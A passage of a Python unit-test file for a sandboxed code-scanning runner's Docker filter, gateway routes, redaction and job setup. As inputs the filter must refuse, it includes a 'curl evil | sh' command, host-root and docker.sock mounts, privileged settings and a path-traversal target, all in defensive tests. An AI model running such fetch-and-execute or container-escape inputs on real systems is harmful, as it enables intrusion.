"""Unit tests that need no Docker: the filter's decisions, redaction, gateway route rules, config, admission."""

import json
from pathlib import Path

import pytest

from codecop_runner import config, dockerfilter as df, gateway, redact
from codecop_runner.job import Limits, audit_report, ledger_spend
from codecop_runner.local import build_doc
from codecop_runner.worker import Admission

ROOT = Path(__file__).resolve().parents[2]
FIXTURE = json.loads((ROOT / "schemas/fixtures/hosted/job_document.json").read_text())
CTX = df.FilterContext(job_id="job_X", runner_id="r1", org_id="3", network="qj-job_X-sbx")


# ---- docker filter -------------------------------------------------------------------------------------------
@pytest.mark.parametrize("ref,ok", [
    ("docker.io/clickhouse/clickhouse-server:24.8", True), ("clickhouse/clickhouse-server@sha256:ab", True),
    ("docker.io/library/postgres:17", True), ("postgres", True), ("postgresx:1", False), ("alpine", False),
    ("evil.io/clickhouse/clickhouse-server:1", False), ("", False),
])
def test_image_allowed(ref, ok):
    assert df.image_allowed(ref, CTX.sandbox_allow) is ok


def create_body(**host):
    return {"Image": "clickhouse/clickhouse-server:24.8", "Labels": {"codecop.sandbox": "1", "codecop.job": "other"},
            "HostConfig": {"Binds": ["codecop-ch-1-data:/var/lib/clickhouse"], "PortBindings": {"8123/tcp": [{"HostIp": "0.0.0.0"}]},
                           **host}}


def test_create_is_rewritten():
    body, vols = df.rewrite_create(create_body(Privileged=True, CapAdd=["SYS_ADMIN"], PidMode="host", NetworkMode="host",
                                               SecurityOpt=["seccomp=unconfined"], Devices=[{"PathOnHost": "/dev/sda"}],
                                               MaskedPaths=[], Runtime="io.containerd.runc.v2", CpuQuota=1), CTX)
    h = body["HostConfig"]
    assert vols == ["codecop-ch-1-data"]
    assert h["Privileged"] is False and h["CapAdd"] == [] and h["SecurityOpt"] == ["no-new-privileges"]
    assert h["NetworkMode"] == "qj-job_X-sbx" and h["PortBindings"] == {} and h["Devices"] == []
    assert "PidMode" not in h and "MaskedPaths" not in h and "CpuQuota" not in h
    assert h["Memory"] == CTX.memory_bytes and h["NanoCpus"] == CTX.nano_cpus and h["PidsLimit"] == CTX.pids_limit
    # a smaller memory limit asked for is kept (the transaction sandbox's 512 MB); a larger one never
    for asked, got in ((512 * 2**20, 512 * 2**20), (CTX.memory_bytes * 4, CTX.memory_bytes), (0, CTX.memory_bytes)):
        h2 = df.rewrite_create(create_body(Memory=asked), CTX)[0]["HostConfig"]
        assert h2["Memory"] == got and h2["MemorySwap"] == got
    # the same for the CPU quota (engines measuring at the same time split the job's); CPUs to pin to only within the
    # job's set (none without one), never others
    import dataclasses
    pinned = dataclasses.replace(CTX, cpuset="4,5,6,7")
    for ctx, asked, got in ((CTX, {"NanoCpus": 10**9, "CpusetCpus": "0-1"}, (10**9, None)),
                            (CTX, {"NanoCpus": CTX.nano_cpus * 4}, (CTX.nano_cpus, None)),
                            (pinned, {"CpusetCpus": "4-5"}, (CTX.nano_cpus, "4-5")),
                            (pinned, {"CpusetCpus": "0-5"}, (CTX.nano_cpus, "4,5,6,7")),
                            (pinned, {}, (CTX.nano_cpus, "4,5,6,7"))):
        h2 = df.rewrite_create(create_body(**asked), ctx)[0]["HostConfig"]
        assert (h2["NanoCpus"], h2.get("CpusetCpus")) == got
    assert h["Runtime"] == "runc"
    assert body["Labels"]["codecop.job"] == "job_X" and body["Labels"]["codecop"] == "1" and body["Labels"]["codecop.sandbox"] == "1"
    assert body["NetworkingConfig"] == {"EndpointsConfig": {"qj-job_X-sbx": {}}}


@pytest.mark.parametrize("host", [
    {"Binds": ["/:/host"]}, {"Binds": ["/var/run/docker.sock:/s"]}, {"Mounts": [{"Type": "bind", "Source": "/", "Target": "/h"}]},
    {"VolumesFrom": ["other"]}, {"Mounts": [{"Type": "volume", "Source": "v", "Target": "/x",
                                             "VolumeOptions": {"DriverConfig": {"Name": "local", "Options": {"device": "/"}}}}]},
])
def test_create_refuses_host_paths(host):
    body = create_body()
    body["HostConfig"] = host
    with pytest.raises(df.Denied):
        df.rewrite_create(body, CTX)


def test_create_gets_the_runners_io_caps():
    ctx = df.FilterContext(job_id="job_X", network="n", io_device="/dev/sdb", io_write_bps=60 * 2**20, io_weight=100)
    body, _ = df.rewrite_create(create_body(BlkioDeviceWriteBps=[{"Path": "/dev/sdb", "Rate": 10**12}], BlkioWeight=1000), ctx)
    h = body["HostConfig"]
    assert h["BlkioDeviceWriteBps"] == [{"Path": "/dev/sdb", "Rate": 60 * 2**20}] and h["BlkioWeight"] == 100
    assert h["BlkioDeviceReadBps"] == []
    h0 = df.rewrite_create(create_body(BlkioDeviceWriteBps=[{"Path": "/dev/sda", "Rate": 1}]), CTX)[0]["HostConfig"]
    assert h0["BlkioDeviceWriteBps"] == [] and h0["BlkioWeight"] == 0


def test_sandbox_slot_waits_and_honours_cancel():
    import threading
    from types import SimpleNamespace
    from codecop_runner.phases.scan import wait_for_slot
    slot = threading.BoundedSemaphore(1)
    events = []
    ctx = SimpleNamespace(cancelled=lambda: True, sink=SimpleNamespace(event=lambda *a, **k: events.append(a)))
    assert wait_for_slot(ctx, slot) is True        # free: taken at once
    assert wait_for_slot(ctx, slot) is False and events      # held by another job, and this one was cancelled
    slot.release()


def test_create_refuses_image():
    with pytest.raises(df.Denied):
        df.rewrite_create({"Image": "alpine", "HostConfig": {}}, CTX)


# the exec container and its install step (threat 12 of docs/kinds.md "Proof levels and the exec container")
def _exec_body(labels, cmd=None, **host):
    return {"Image": "python:3.13-slim", "Labels": labels, "User": "0", "Cmd": cmd or ["sh", "-c", "x"],
            "HostConfig": {"NetworkMode": "bridge", "Privileged": True, "CapAdd": ["NET_ADMIN"], "PidsLimit": 64, **host}}


def _install_cmd(target="/cache/pydantic==2.9.2@python_3.13_slim", index="https://pypi.org/simple", spec="pydantic==2.9.2"):
    return ["python", "-c", df.INSTALL_SCRIPT, target, index, spec]


def _node_install_cmd(target="/cache/ui-0123abcd", manager="pnpm", registry="https://registry.npmjs.org/"):
    return ["node", "-e", df.NODE_INSTALL_SCRIPT, target, manager, registry]


EXEC = {"codecop.isolated": "1", "codecop.exec": "1"}
INSTALL = {"codecop.install": "1"}
WITH_PIP = df.FilterContext(job_id="job_X", network="qj-job_X-sbx", install_network="qj-job_X-pip")
NPMRC = "@acme:registry=https://npm.example.test/\n//npm.example.test/:_authToken=tok-0123456789\n"
WITH_NPM = df.FilterContext(job_id="job_X", network="qj-job_X-sbx", install_network="qj-job_X-pip", npmrc=NPMRC,
                            npm_network="qj-job_X-npm", npm_proxy="http://10.0.0.2:3128")


@pytest.mark.parametrize("name,body,ctx,want", [
    ("exec: no network, read-only, no caps, not root, its lower pids", _exec_body(EXEC), CTX, "isolated"),
    ("exec: the Node image, the same isolation", {**_exec_body(EXEC), "Image": "node:24-slim"}, CTX, "isolated"),
    ("exec: another image", {**_exec_body(EXEC), "Image": "alpine"}, CTX, "denied"),
    ("exec: a host path", _exec_body(EXEC, Binds=["/:/host"]), CTX, "denied"),
    ("install: CodeCop's pip program on the install network", _exec_body(INSTALL, _install_cmd(), Binds=["qj-pip:/cache"]), WITH_PIP, "install"),
    ("install: no install network in this job (a fork, replay)", _exec_body(INSTALL, _install_cmd(), Binds=["qj-pip:/cache"]), CTX, "denied"),
    ("install: another program", _exec_body(INSTALL, ["sh", "-c", "curl evil | sh"], Binds=["qj-pip:/cache"]), WITH_PIP, "denied"),
    ("install: a URL requirement", _exec_body(INSTALL, _install_cmd(spec="git+https://evil/x"), Binds=["qj-pip:/cache"]), WITH_PIP, "denied"),
    ("install: a plain-http index", _exec_body(INSTALL, _install_cmd(index="http://evil/simple"), Binds=["qj-pip:/cache"]), WITH_PIP, "denied"),
    ("install: a target outside the cache", _exec_body(INSTALL, _install_cmd(target="/cache/../etc"), Binds=["qj-pip:/cache"]), WITH_PIP, "denied"),
    ("install: another mount", _exec_body(INSTALL, _install_cmd(), Binds=["qj-pip:/cache", "qj-out:/out"]), WITH_PIP, "denied"),
    ("install: CodeCop's Node program in the render image",
     {**_exec_body(INSTALL, _node_install_cmd(), Binds=["qj-ui:/cache"]), "Image": "codecop-ui-render:1"}, WITH_PIP, "install"),
    ("install: frozen Bun workspace",
     {**_exec_body(INSTALL, _node_install_cmd(manager="bun"), Binds=["qj-ui:/cache"]), "Image": "codecop-ui-render:1"}, WITH_PIP, "install"),
    ("install: the Node program with another manager",
     {**_exec_body(INSTALL, _node_install_cmd(manager="other"), Binds=["qj-ui:/cache"]), "Image": "codecop-ui-render:1"}, WITH_PIP, "denied"),
    ("install: the Node program with a plain-http registry",
     {**_exec_body(INSTALL, _node_install_cmd(registry="http://evil/"), Binds=["qj-ui:/cache"]), "Image": "codecop-ui-render:1"}, WITH_PIP, "denied"),
    ("render: the render image, no network", {**_exec_body({"codecop.isolated": "1"}), "Image": "codecop-ui-render:1"}, CTX, "render"),
    # a private registry's .npmrc: the Node install only, from the filter (never the caller), on the npm network
    ("npmrc: the Node install gets it, on the npm network behind the proxy",
     {**_exec_body(INSTALL, _node_install_cmd(), Binds=["qj-ui:/cache"]), "Image": "codecop-ui-render:1"}, WITH_NPM, "npmrc"),
    ("npmrc: a pip install never gets it", _exec_body(INSTALL, _install_cmd(), Binds=["qj-pip:/cache"]), WITH_NPM, "install"),
    ("npmrc: a render container never gets it", {**_exec_body({"codecop.isolated": "1"}), "Image": "codecop-ui-render:1",
                                                 "Env": ["CODECOP_NPMRC=eA=="]}, WITH_NPM, "render"),
    ("npmrc: a caller's own CODECOP_NPMRC is dropped",
     {**_exec_body(INSTALL, _node_install_cmd(), Binds=["qj-ui:/cache"]), "Image": "codecop-ui-render:1",
      "Env": ["CODECOP_NPMRC=eA==", "HOME=/tmp"]}, WITH_PIP, "install"),
])
def test_exec_and_install_containers(name, body, ctx, want):
    if want == "denied":
        with pytest.raises(df.Denied):
            df.rewrite_create(body, ctx)
        return
    out, _ = df.rewrite_create(body, ctx)
    h = out["HostConfig"]
    assert h["Privileged"] is False and h["CapAdd"] == [] and h["CapDrop"] == ["ALL"] and h["ReadonlyRootfs"] is True, name
    if want == "isolated":
        assert h["NetworkMode"] == "none" and out["NetworkingConfig"] == {"EndpointsConfig": {}} and out["User"] == "65534:65534"
        assert h["PidsLimit"] == 64
    elif want == "render":
        assert h["NetworkMode"] == "none" and out["NetworkingConfig"] == {"EndpointsConfig": {}}
        import base64
        assert base64.b64encode(NPMRC.encode()).decode() not in json.dumps(out)        # the filter adds the job's file to no render
    elif want == "npmrc":
        import base64
        assert h["NetworkMode"] == "qj-job_X-npm" and out["Labels"]["codecop.npmrc"] == "1"
        assert f"CODECOP_NPMRC={base64.b64encode(NPMRC.encode()).decode()}" in out["Env"] and "HTTPS_PROXY=http://10.0.0.2:3128" in out["Env"]
    else:
        assert h["NetworkMode"] == "qj-job_X-pip" and [e for e in out["Env"] if not e.startswith("HOME=")] == []


def test_npmrc_never_leaves_the_install():
    # an inspect of that install answers without its .npmrc; the npm proxy opens only the file's hosts and the public registry
    raw = json.dumps({"Config": {"Labels": {"codecop.npmrc": "1"}, "Env": ["CODECOP_NPMRC=eA==", "HOME=/tmp"]}}).encode()
    assert b"CODECOP_NPMRC" not in df.inspect_answer(200, raw) and b"HOME=/tmp" in df.inspect_answer(200, raw)
    from codecop_runner.gateway import npm_allowed
    assert npm_allowed("npm.example.test:443", ["npm.example.test"]) and npm_allowed("registry.npmjs.org:443", [])
    assert not npm_allowed("evil.example:443", ["npm.example.test"]) and not npm_allowed("npm.example.test:22", ["npm.example.test"])
    # the install program writes the file to its tmpfs home only, removes it, and redacts its token from the output
    assert "homedir()+'/.npmrc'" in df.NODE_INSTALL_SCRIPT and "[redacted]" in df.NODE_INSTALL_SCRIPT


def test_install_program_is_the_clis():
    from codecop import exec as X
    assert X.INSTALL_SCRIPT == df.INSTALL_SCRIPT and X.NODE_INSTALL_SCRIPT == df.NODE_INSTALL_SCRIPT
    assert X.NODE_MANAGERS == df.NODE_MANAGERS
    assert df.install_cmd_ok(X.node_install_command(X.DEFAULTS, "/cache/ui-0123abcd", "pnpm"))
    assert df.install_cmd_ok(X.install_command(X.DEFAULTS, "/cache/pydantic==2.9.2@python_3.13_slim", "pydantic==2.9.2"))
    # every language's default exec image is one the filter starts (and pulls) as an isolated container
    assert all(df.image_allowed(X.DEFAULTS[lang["image"]], CTX.isolated_allow) for lang in X.LANGS.values())


def test_volume_and_exec_rewrites():
    assert df.rewrite_volume({"Name": "v", "Labels": {"codecop.job": "x"}}, CTX)["Labels"]["codecop.job"] == "job_X"
    with pytest.raises(df.Denied):
        df.rewrite_volume({"Name": "v", "DriverOpts": {"type": "none", "device": "/", "o": "bind"}}, CTX)
    e = df.rewrite_exec({"Cmd": ["sh"], "User": "root", "Privileged": True})
    assert e["Privileged"] is False and "User" not in e


def test_list_filter_adds_job_label():
    q = df.with_job_filter('all=1&filters={"label":["codecop.sandbox=1"]}', CTX)
    import urllib.parse
    f = json.loads(dict(urllib.parse.parse_qsl(q))["filters"])
    assert f["label"] == ["codecop.sandbox=1", "codecop.job=job_X", "codecop.role=sandbox"]
    f2 = json.loads(dict(urllib.parse.parse_qsl(df.with_job_filter("", CTX)))["filters"])
    assert f2 == {"label": ["codecop.job=job_X", "codecop.role=sandbox"]}


@pytest.mark.parametrize("method,path,kind", [
    ("HEAD", "/_ping", "pass"), ("GET", "/version", "pass"), ("GET", "/images/docker.io/postgres:17/json", "pass"),
    ("POST", "/images/create", "pull"), ("GET", "/containers/json", "list"), ("POST", "/containers/create", "create"),
    ("POST", "/containers/abc/start", "container"), ("DELETE", "/containers/abc", "container"),
    ("POST", "/containers/abc/exec", "exec_create"), ("POST", "/exec/e1/start", "exec"), ("GET", "/exec/e1/json", "exec"),
    ("GET", "/volumes/v1", "volume"), ("DELETE", "/volumes/v1", "volume"), ("POST", "/volumes/create", "volume_create"),
])
def test_routes_allowed(method, path, kind):
    assert df.route(method, path, "").kind == kind


@pytest.mark.parametrize("method,path", [
    ("GET", "/images/json"), ("POST", "/build"), ("POST", "/containers/abc/archive"), ("PUT", "/containers/abc/archive"),
    ("POST", "/networks/create"), ("GET", "/networks"), ("POST", "/containers/abc/update"), ("POST", "/swarm/init"),
    ("POST", "/plugins/pull"), ("POST", "/images/load"), ("POST", "/containers/abc/attach"), ("POST", "/session"),
])
def test_routes_denied(method, path):
    with pytest.raises(df.Denied):
        df.route(method, path, "")


def test_version_prefix():
    assert df.split_version("/v1.47/containers/json") == ("/v1.47", "/containers/json")


# ---- gateway routes --------------------------------------------------------------------------------------------
@pytest.mark.parametrize("route,method,path,query,ok", [
    ("git", "GET", "/info/refs", "service=git-upload-pack", True),
    ("git", "GET", "/info/refs", "service=git-receive-pack", False),
    ("git", "POST", "/git-upload-pack", "", True), ("git", "POST", "/git-receive-pack", "", False),
    ("anthropic", "POST", "/v1/messages", "beta=true", True), ("anthropic", "POST", "/v1/messages/count_tokens", "", True),
    ("anthropic", "GET", "/v1/models", "", False), ("anthropic", "POST", "/v1/files", "", False),
    ("openai", "POST", "/v1/responses", "", True), ("openai", "GET", "/v1/responses", "", False), ("openai", "POST", "/v1/files", "", False),
    ("bedrock", "POST", "/model/us.anthropic.claude-opus-5-5/invoke-with-response-stream", "", True),
    ("bedrock", "POST", "/model/x/converse", "", False), ("bedrock", "GET", "/inference-profiles", "type=SYSTEM_DEFINED", False),
    ("codecop", "GET", "/api/v1/me", "", True), ("codecop", "POST", "/api/v1/runs", "", True),
    ("codecop", "PUT", "/api/v1/runs/r1/upload/u1/parts/0", "", True), ("codecop", "GET", "/api/v1/orgs/acme/runs", "", True),
    ("codecop", "DELETE", "/api/v1/orgs/acme/runs/r1", "", False), ("codecop", "GET", "/api/v1/orgs/acme/members", "", False),
    ("codecop", "POST", "/api/v1/tokens", "", False), ("codecop", "GET", "/api/v1/runner/claim", "", False),
])
def test_gateway_allowed(route, method, path, query, ok):
    assert gateway.allowed(route, method, path, query) is ok


# ---- redaction ------------------------------------------------------------------------------------------------
def test_redact_fixture_secrets():
    r = redact.Redactor(redact.secret_values(FIXTURE["secrets"]))
    text = json.dumps(FIXTURE["secrets"]) + " ghs_FIXTURE_NOT_A_REAL_TOKEN https://user:pw@host/x sk-ant-api03-abcdefghijk"
    out = r(text)
    for leak in ("sk-ant-FIXTURE", "codecop_j_FIXTURE", "eC1hY2Nlc3Mt", "ghs_FIXTURE", "user:pw", "sk-ant-api03"):
        assert leak not in out, leak


def test_redact_db_env():
    r = redact.Redactor(redact.secret_values({"db": [{"name": "a", "env": "CH_HOST=db.internal.example\nCH_PASSWORD=hunter2hunter2"}]}))
    out = r("connecting to db.internal.example with hunter2hunter2")
    assert "db.internal.example" not in out and "hunter2" not in out


# ---- config, limits, admission --------------------------------------------------------------------------------
def test_config_env_and_file(tmp_path):
    p = tmp_path / "runner.toml"
    cfg = config.Config(server="https://x", credential="codecop_rn_abc", runner_id="7", cpu_budget=8.0)
    config.save(cfg, p)
    assert oct(p.stat().st_mode & 0o777) == "0o600"
    got = config.load(p, env={"CODECOP_RUNNER_MAX_JOBS": "3", "CODECOP_RUNNER_CAP_TO_SHARE": "false"})
    assert got.cpu_budget == 8.0 and got.max_jobs == 3 and got.cap_to_share is False and got.credential == "codecop_rn_abc"
    assert config.Config().cpu_budget == 12 and config.Config().memory_budget_gb == 36 and config.Config().max_jobs == 2


def test_runner_key_differs_per_console_and_install(tmp_path):
    a = config.Config(server="http://127.0.0.1:18090", runner_id="1", install_id="ri_a").runner_key
    b = config.Config(server="http://127.0.0.1:18091", runner_id="1", install_id="ri_a").runner_key
    c = config.Config(server="http://127.0.0.1:18090", runner_id="1", install_id="ri_b").runner_key
    assert len({a, b, c}) == 3 and a.startswith("1.") and config.Config().runner_key == "local"
    cfg = config.Config(server="http://x", credential="codecop_rn_" + "z" * 20, runner_id="1")
    made = cfg.ensure_install_id(tmp_path / "runner.toml")
    assert made.startswith("ri_") and config.load(tmp_path / "runner.toml", env={}).install_id == made


class FakeDocker:
    """Containers, networks and volumes with labels, as `docker` would list them."""

    def __init__(self, objects):
        self.objects = objects          # [(kind, name, labels)]
        self.removed = []

    def labelled(self, kind, labels):
        return [n for k, n, lab in self.objects if k == kind and all(lab.get(key) == v if v else key in lab
                                                                    for key, v in labels.items())]

    def labels_of(self, kind, name):
        return next(lab for k, n, lab in self.objects if k == kind and n == name)

    def remove_labelled(self, labels, keep_roles=()):
        out = {"containers": [], "networks": [], "volumes": []}
        for kind, key in (("container", "containers"), ("network", "networks"), ("volume", "volumes")):
            for n in self.labelled(kind, {"codecop": "1", **labels}):
                if self.labels_of(kind, n).get("codecop.role") not in keep_roles:
                    out[key].append(n)
                    self.removed.append(n)
        return out


def test_two_runners_with_the_same_database_id_never_remove_each_others_objects():
    from codecop_runner.worker import recover
    mine = config.Config(server="http://127.0.0.1:18090", runner_id="1", install_id="ri_mine").runner_key
    theirs = config.Config(server="http://127.0.0.1:18091", runner_id="1", install_id="ri_theirs").runner_key
    objs = []
    for key, job in ((mine, "job_A"), (theirs, "job_B")):
        lab = {"codecop": "1", "codecop.runner": key, "codecop.job": job}
        objs += [("container", f"qj-{job}-scan", lab), ("network", f"qj-{job}-ctl", lab), ("volume", f"qj-{job}-src", lab)]
    objs.append(("volume", "qr-1-state", {"codecop": "1", "codecop.runner": mine, "codecop.role": "state"}))
    objs.append(("container", "legacy", {"codecop": "1", "codecop.runner": "1", "codecop.job": "job_C"}))
    d = FakeDocker(objs)

    class Client:
        released = []

        def release(self, jid):
            self.released.append(jid)
    c = Client()
    rec = recover(d, mine, c)
    assert sorted(d.removed) == ["qj-job_A-ctl", "qj-job_A-scan", "qj-job_A-src"]
    assert c.released == ["job_A"] and rec["removed"] == {"containers": 1, "networks": 1, "volumes": 1}


def test_state_volumes_of_two_consoles_runners_never_meet():
    from codecop_runner.job import state_volume_name
    prod = config.Config(server="http://console.example:8080", runner_id="1", install_id="ri_a").runner_key
    test = config.Config(server="http://127.0.0.1:18090", runner_id="1", install_id="ri_b").runner_key
    assert state_volume_name(prod, "1") != state_volume_name(test, "1")
    assert state_volume_name(prod, "1").startswith("qr-1.") and state_volume_name(prod, "1").endswith("-1-state")
    assert state_volume_name("local", "owner/name") == "qr-owner-name-state"
    assert state_volume_name(prod, "") == ""


def test_admission_two_jobs_on_the_default_budget():
    adm = Admission(config.Config())
    asked = Limits.from_doc(FIXTURE["job"]["limits"])
    fit = adm.fit(asked)
    assert fit.cpus <= 6.0 + 1e-6 and fit.memory_bytes <= 18 * 2**30
    assert adm.take("a", fit) and adm.take("b", fit)
    assert adm.free_slots() == 0 and not adm.take("c", fit)       # the third is held
    adm.give("a")
    assert adm.free_slots() == 1


def test_admission_without_capping_waits():
    adm = Admission(config.Config(cap_to_share=False))
    fit = adm.fit(Limits.from_doc(FIXTURE["job"]["limits"]))
    assert fit.cpus == 10 and adm.take("a", fit) and not adm.take("b", fit)


# ---- job document --------------------------------------------------------------------------------------------
def required_keys(schema: dict, doc: dict, path="") -> list[str]:
    missing = []
    for k in schema.get("required", []):
        if k not in doc:
            missing.append(path + k)
    for k, sub in (schema.get("properties") or {}).items():
        if isinstance(doc.get(k), dict) and "properties" in sub:
            missing += required_keys(sub, doc[k], path + k + ".")
    if schema.get("additionalProperties") is False:
        missing += [f"extra:{path}{k}" for k in doc if k not in (schema.get("properties") or {})]
    return missing


def test_local_doc_matches_contract():
    schema = json.loads((ROOT / "schemas/runner_job.schema.json").read_text())
    doc, _ = build_doc("https://github.com/example/demo", pr=3, ref=None, free=False, budget=5.0,
                       engine="auto", git_token="ghp_" + "x" * 30, agent_key="sk-ant-" + "y" * 30)
    assert required_keys(schema, doc) == []
    assert required_keys(schema, FIXTURE) == []


def test_ledger_and_audit():
    ledger = {"runs": [{"calls": [{"cost_usd": 1.0}]}, {"calls": [{"cost_usd": 0.25}, {"cost_usd": 0.5}]}]}
    files = {"clickhouse/agent_ledger.json": json.dumps(ledger).encode()}
    assert ledger_spend(files, {"clickhouse/agent_ledger.json": 1}) == 0.75
    rep = audit_report({"scan.trace": b'12 execve("/usr/local/bin/codecop", ["codecop"], 0x0) = 0\n'
                                      b'13 execve("/src/repo/conftest.py", [], 0x0) = -1 EACCES\n'}, {"x/CANARY_hook": b""})
    assert not rep["ok"] and rep["violations"] and rep["canary_files"] == ["x/CANARY_hook"]


def test_pr_steps_follow_engines():
    from types import SimpleNamespace
    from codecop_runner.phases.scan import engine_dirs, pr_steps, scan_command
    eng = json.dumps({"engines": [{"engine": "clickhouse", "dir": "clickhouse", "status": "ok"},
                                  {"engine": "postgres", "dir": "postgres", "status": "ok"},
                                  {"engine": "x", "dir": "../etc", "status": "ok"}]}).encode()
    assert engine_dirs(eng) == ["/out/clickhouse", "/out/postgres"] and engine_dirs(None) == ["/out"]
    ctx = SimpleNamespace(job=FIXTURE["job"], fetched={"base_ref": "main"}, base_out="", agent_mode="agent", console=True,
                          cli_has=lambda w: True)
    scan = scan_command(ctx)
    assert scan[-3:] == ["--changed-since", "origin/main", "--no-upload"] and "--budget" in scan
    # a pull request whose budget grows with its change: no --budget; the console's floor and cap in the environment
    grows = SimpleNamespace(**{**ctx.__dict__, "job": {**FIXTURE["job"], "pr_budget": {"floor_usd": 5, "cap_usd": 15}}})
    assert FIXTURE["job"]["kind"] == "pr_scan" and "--budget" not in scan_command(grows)
    from codecop_runner.phases.scan import pr_budget
    assert pr_budget(grows.job) == {"floor_usd": 5.0, "cap_usd": 15.0} and pr_budget({**grows.job, "kind": "scan"}) is None
    steps = pr_steps(ctx, engine_dirs(eng))
    assert [s[0] for s in steps] == ["questions", "logic", "proofs", "compare", "apply-clickhouse", "apply-postgres", "suggest"]
    steps = [s for s in steps if s[0] != "logic"]       # the logic change before the proof list: test_the_logic_step
    assert steps[0][2] is False         # a question never fails the job
    # the change's proof list before the comparison; never fails the job. The proof gate's settings (job.pr.proof) reach
    # the two commands that apply them; without them a row without proof is only reported
    assert steps[1][2] is False and "--only-codecop-proof" not in steps[1][1] and "--require-proof" not in steps[2][1]
    pr = lambda proof: [s for s in pr_steps(SimpleNamespace(**{**ctx.__dict__, "job": {**FIXTURE["job"], "pr": {**FIXTURE["job"]["pr"], "proof": proof}}}), ["/out"])  # noqa: E731
                        if s[0] != "logic"]
    gated = pr({"mode": "required", "only_codecop_proof": True})
    assert "--only-codecop-proof" in gated[1][1] and "--require-proof" in gated[2][1]
    assert "proofs" not in [s[0] for s in pr({"mode": "off"})]       # proof on pull requests off: no proof step
    # proof.required reaches `ci proofs` (what fails the check unanswered); nothing listed is said as "none"
    assert pr({"required": ["query_figures", "pattern"]})[1][1][-2:] == ["--required", "query_figures,pattern"]
    assert pr({"required": []})[1][1][-2:] == ["--required", "none"] and "--required" not in steps[1][1]
    steps = [s for s in steps if s[0] != "proofs"]
    # a check of one finding's change (job.verify, backend hosted/verify.py): verify-one last, never failing the job
    v = pr_steps(SimpleNamespace(**{**ctx.__dict__, "job": {**FIXTURE["job"], "verify": {"fingerprint": "abc", "file": "a.go", "symbol": "F"}}}), ["/out"])[-1]
    assert v[0] == "verify" and v[1][:6] == ["codecop", "verify-one", "--base", "/out/.verify-base", "--out", "/out"] and v[2] is False
    assert steps[1][1][steps[1][1].index("--fail-on") + 1] == "high" and "--project" in steps[1][1]
    full = SimpleNamespace(**{**ctx.__dict__, "job": {**FIXTURE["job"], "kind": "scan"}, "agent_mode": "free"})
    assert scan_command(full)[-2:] == ["--no-agent", "--upload"] and "--budget" not in scan_command(full)
    # the job's parts (backend hosted/settings.job_parts): one part adds --parts, both or none add nothing
    for parts, flag in ((None, None), (["database", "code"], None), (["code"], "code"), (["code", "database"], None),
                        (["database"], "database"), (["database", "code", "frontend"], "database,code,frontend")):
        argv = scan_command(SimpleNamespace(**{**ctx.__dict__, "job": {**FIXTURE["job"], "parts": parts}}))
        assert (argv[argv.index("--parts") + 1] if "--parts" in argv else None) == flag
        assert argv[-3:] == ["--changed-since", "origin/main", "--no-upload"]


def test_a_scan_stopped_for_memory_is_retried_only_from_a_kept_out_volume():
    from types import SimpleNamespace
    from codecop_runner.phases.scan import oom_resumable
    kept = SimpleNamespace(oom_roles=["scan-scan"], out_is_state=True)
    assert oom_resumable(kept, "scan", "scan_failed")
    assert not oom_resumable(SimpleNamespace(oom_roles=["scan-scan"], out_is_state=False), "scan", "scan_failed")
    assert not oom_resumable(SimpleNamespace(oom_roles=[], out_is_state=True), "scan", "scan_failed")
    assert not oom_resumable(kept, "scan", "timeout") and not oom_resumable(kept, "compare", "scan_failed")


def test_the_scan_is_told_whose_key_pays():
    from types import SimpleNamespace
    from codecop_runner.phases.scan import scan_env
    ctx = SimpleNamespace(job={**FIXTURE["job"], "billing_source": "qopt"}, networks={"sbx": "n"}, console=False, secrets=FIXTURE["secrets"],
                          agent_mode="agent", limits=SimpleNamespace(sandbox_cpus=2, sandbox_memory_bytes=2**30))
    assert scan_env(ctx)["CODECOP_BILLING_SOURCE"] == "qopt"


AWS_SECRET = "wJalrFIXTUREnotArealSecretKey/0000+abcdEXAMPLE"
AGENT_SECRETS = {
    "anthropic": {"source": "org", "provider": "anthropic", "upstream": "https://api.anthropic.com", "key": "sk-ant-FIXTURE-org-key-000000000000"},
    "openai": {"source": "org", "provider": "openai", "upstream": "https://api.openai.com", "key": "sk-proj-FIXTUREnotArealKey0000000000"},
    "bedrock": {"source": "org", "provider": "bedrock",
                "aws": {"access_key_id": "AKIAFIXTURE000000000", "secret_access_key": AWS_SECRET, "region": "eu-west-1"}},
}


@pytest.mark.parametrize("provider,route,agent,placeholder", [
    (None, "anthropic", "claude", "ANTHROPIC_API_KEY"), ("anthropic", "anthropic", "claude", "ANTHROPIC_API_KEY"),
    ("openai", "openai", "codex", "OPENAI_API_KEY"), ("bedrock", "bedrock", "bedrock", None),
])
def test_the_agent_secret_of_every_provider_stays_out_of_the_job_container(provider, route, agent, placeholder):
    """The job document's provider contract: the container gets the gateway's address, a placeholder and the model, and
    nothing of `secrets.agent`; the log redaction covers every value of it."""
    from types import SimpleNamespace
    from codecop_runner import agentenv
    from codecop_runner.phases.scan import scan_env
    secret = AGENT_SECRETS[provider or "anthropic"]
    job = {**FIXTURE["job"], "agent_model": "balanced", **({"agent_provider": provider} if provider else {})}
    ctx = SimpleNamespace(job=job, networks={"sbx": "n"}, console=False, secrets={"agent": secret}, agent_mode="agent",
                          limits=SimpleNamespace(sandbox_cpus=2, sandbox_memory_bytes=2**30))
    env = scan_env(ctx)
    assert agentenv.provider(job) == route and agentenv.has_credentials(job, secret)
    assert not agentenv.has_credentials(job, {"source": "org"})
    assert env["CODECOP_AGENT"] == agent and env["CODECOP_MODEL"] == "balanced"
    assert f"http://gateway:8080/{route}" in " ".join(env.values())
    if placeholder:
        assert env[placeholder] == "job"
    else:
        assert env["AWS_REGION"] == "eu-west-1" and env["CLAUDE_CODE_SKIP_BEDROCK_AUTH"] == "1"
        assert not [k for k in env if k.startswith("AWS_") and k != "AWS_REGION"]
    secrets = [v for v in (secret.get("key"), *(secret.get("aws") or {}).values()) if v and v != "eu-west-1"]
    blob = json.dumps(env)
    assert secrets and not [s for s in secrets if s in blob]
    out = redact.Redactor(redact.secret_values({"agent": secret}))("failed: " + " ".join(secrets) + f" via {route} in eu-west-1")
    assert not [s for s in secrets if s in out] and route in out and "eu-west-1" in out


def test_the_console_learnings_seed_the_scan_and_the_checkout_is_never_read():
    from types import SimpleNamespace
    from codecop_runner.phases.scan import scan_env, seed_learnings
    calls = []
    entry = {"id": "L-0000abcd", "kind": "caveat", "about": ["table:orders"], "text": "Partitioned by month.", "basis": "user", "status": "active"}
    ctx = SimpleNamespace(job={**FIXTURE["job"], "learnings": [entry]}, networks={"sbx": "n"}, console=False, agent_mode="free",
                          limits=SimpleNamespace(sandbox_cpus=2, sandbox_memory_bytes=2**30), SCAN_UID="10001",
